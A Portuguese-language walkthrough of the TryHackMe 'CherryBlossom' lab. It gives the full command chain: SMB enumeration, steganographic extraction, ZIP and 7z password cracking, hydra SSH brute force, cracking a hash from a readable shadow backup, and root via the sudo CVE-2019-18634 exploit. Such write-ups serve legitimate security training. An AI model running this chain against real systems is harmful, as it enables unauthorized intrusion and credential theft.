# CherryBlossom

Sala: [CherryBlossom](https://tryhackme.com/room/cherryblossom) · Challenge · Hard

Inicie a máquina alvo e use a Kali local conectada à VPN. Substitua `<IP>` pelo endereço mostrado na sala. O desafio encadeia análise de arquivos, quebra de senhas e elevação de privilégios; as três flags aparecem no diário, no usuário comum e no root.

## 1. Compartilhamento e imagem oculta

```bash
export IP=<IP>
nmap -Pn -sV -p22,139,445 "$IP"
smbclient "//$IP/Anonymous" -N -c 'ls; get journal.txt'
file journal.txt
base64 -d journal.txt > journal.png
file journal.png
```

O compartilhamento anônimo fornece um texto Base64 que decodifica para PNG. Use [stegpy](https://github.com/izcoser/stegpy) para extrair o arquivo oculto. Em Kali, instale-o em um ambiente Python isolado se ainda não estiver disponível:

```bash
python3 -m venv /tmp/cherry-stegpy
/tmp/cherry-stegpy/bin/pip install stegpy
/tmp/cherry-stegpy/bin/stegpy journal.png
file _journal.zip
xxd -l 16 _journal.zip
```

O arquivo extraído está disfarçado com bytes iniciais de JPEG. Trabalhe sobre uma cópia e restaure a assinatura ZIP `50 4b 03 04`:

```bash
cp _journal.zip journal-fixed.zip
printf '\x50\x4b\x03\x04' | dd of=journal-fixed.zip bs=1 count=4 conv=notrunc status=none
file journal-fixed.zip
zip2john journal-fixed.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
john --show zip.hash
```

Use a senha recuperada para extrair `Journal.ctz`. Esse arquivo é outro arquivo protegido, desta vez no formato 7z usado pelo CherryTree. Encontre `7z2john.pl` no pacote John da Kali, converta o arquivo em hash e descubra a segunda senha:

```bash
unzip journal-fixed.zip
file Journal.ctz
find /usr/share/john -iname '*7z*john*'
perl /usr/share/john/7z2john.pl Journal.ctz > journal.hash
john --wordlist=/usr/share/wordlists/rockyou.txt journal.hash
john --show journal.hash
7z x Journal.ctz -p'<SENHA_7Z>' -o./journal
```

Se a versão local do `7z2john.pl` pedir um módulo Perl para LZMA, instale a dependência pela distribuição antes de repetir a conversão. Examine o documento XML extraído ou abra `Journal.ctz` no CherryTree com a senha descoberta. A flag do diário está nas anotações:

```bash
find journal -type f
grep -RaoE 'THM\{[^}]+\}' journal/
```

## 2. Credenciais e flag de usuário

O diário menciona `lily` e inclui o anexo `cherry-blossom.list`, uma lista de senhas. Exporte-o pelo CherryTree ou use [cherryblossom_wordlist.py](scripts/cherryblossom_wordlist.py) sobre o XML extraído:

```bash
python3 scripts/cherryblossom_wordlist.py journal/Journal.ctd
hydra -l lily -P cherry-blossom.list ssh://"$IP" -t 4 -f -I
ssh lily@"$IP"
```

No acesso de Lily, examine `/var/backups/shadow.bak`. A cópia é legível e contém o hash do usuário `johan`. Traga esse arquivo para a Kali pelo SSH e teste a lista extraída do diário:

```bash
scp lily@"$IP":/var/backups/shadow.bak .
awk -F: '$1=="johan" {print $2}' shadow.bak > johan.hash
john --format=sha512crypt --wordlist=cherry-blossom.list johan.hash
john --show --format=sha512crypt johan.hash
```

O SSH de Johan está bloqueado; volte à sessão SSH de Lily, troque de usuário com a senha recuperada e leia a segunda flag:

```bash
su - johan
cat ~/user.txt
```

## 3. Elevação para root

Ao executar `sudo -l` como Johan, observe se a digitação da senha mostra asteriscos. Isso revela a opção `pwfeedback`, associada nessa versão do `sudo` à vulnerabilidade **CVE-2019-18634**. Confira a versão e o comportamento antes de usar uma prova de conceito no laboratório:

```bash
sudo -V | head
sudo -l
```

Compile o [PoC de CVE-2019-18634](https://github.com/saleemrashid/sudo-cve-2019-18634) na Kali e copie-o para `/tmp` pelo acesso de Lily:

```bash
git clone https://github.com/saleemrashid/sudo-cve-2019-18634.git
make -C sudo-cve-2019-18634
scp sudo-cve-2019-18634/exploit lily@"$IP":/tmp/cherry-sudo
```

De volta à sessão como Johan, execute o arquivo transferido e confirme a identidade antes de ler a última flag:

```bash
chmod +x /tmp/cherry-sudo
/tmp/cherry-sudo
id
cat /root/root.txt
```

Encerre a máquina alvo ao concluir.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | Journal Flag | `THM{054...}` |
| - | 2 | User Flag | `THM{cb0...}` |
| - | 3 | Root Flag | `THM{d4b...}` |

## Arquivos auxiliares

- [cherryblossom_wordlist.py](scripts/cherryblossom_wordlist.py) — extrai do XML do CherryTree o anexo Base64 com a lista de senhas usada nas etapas de SSH e quebra de hash.
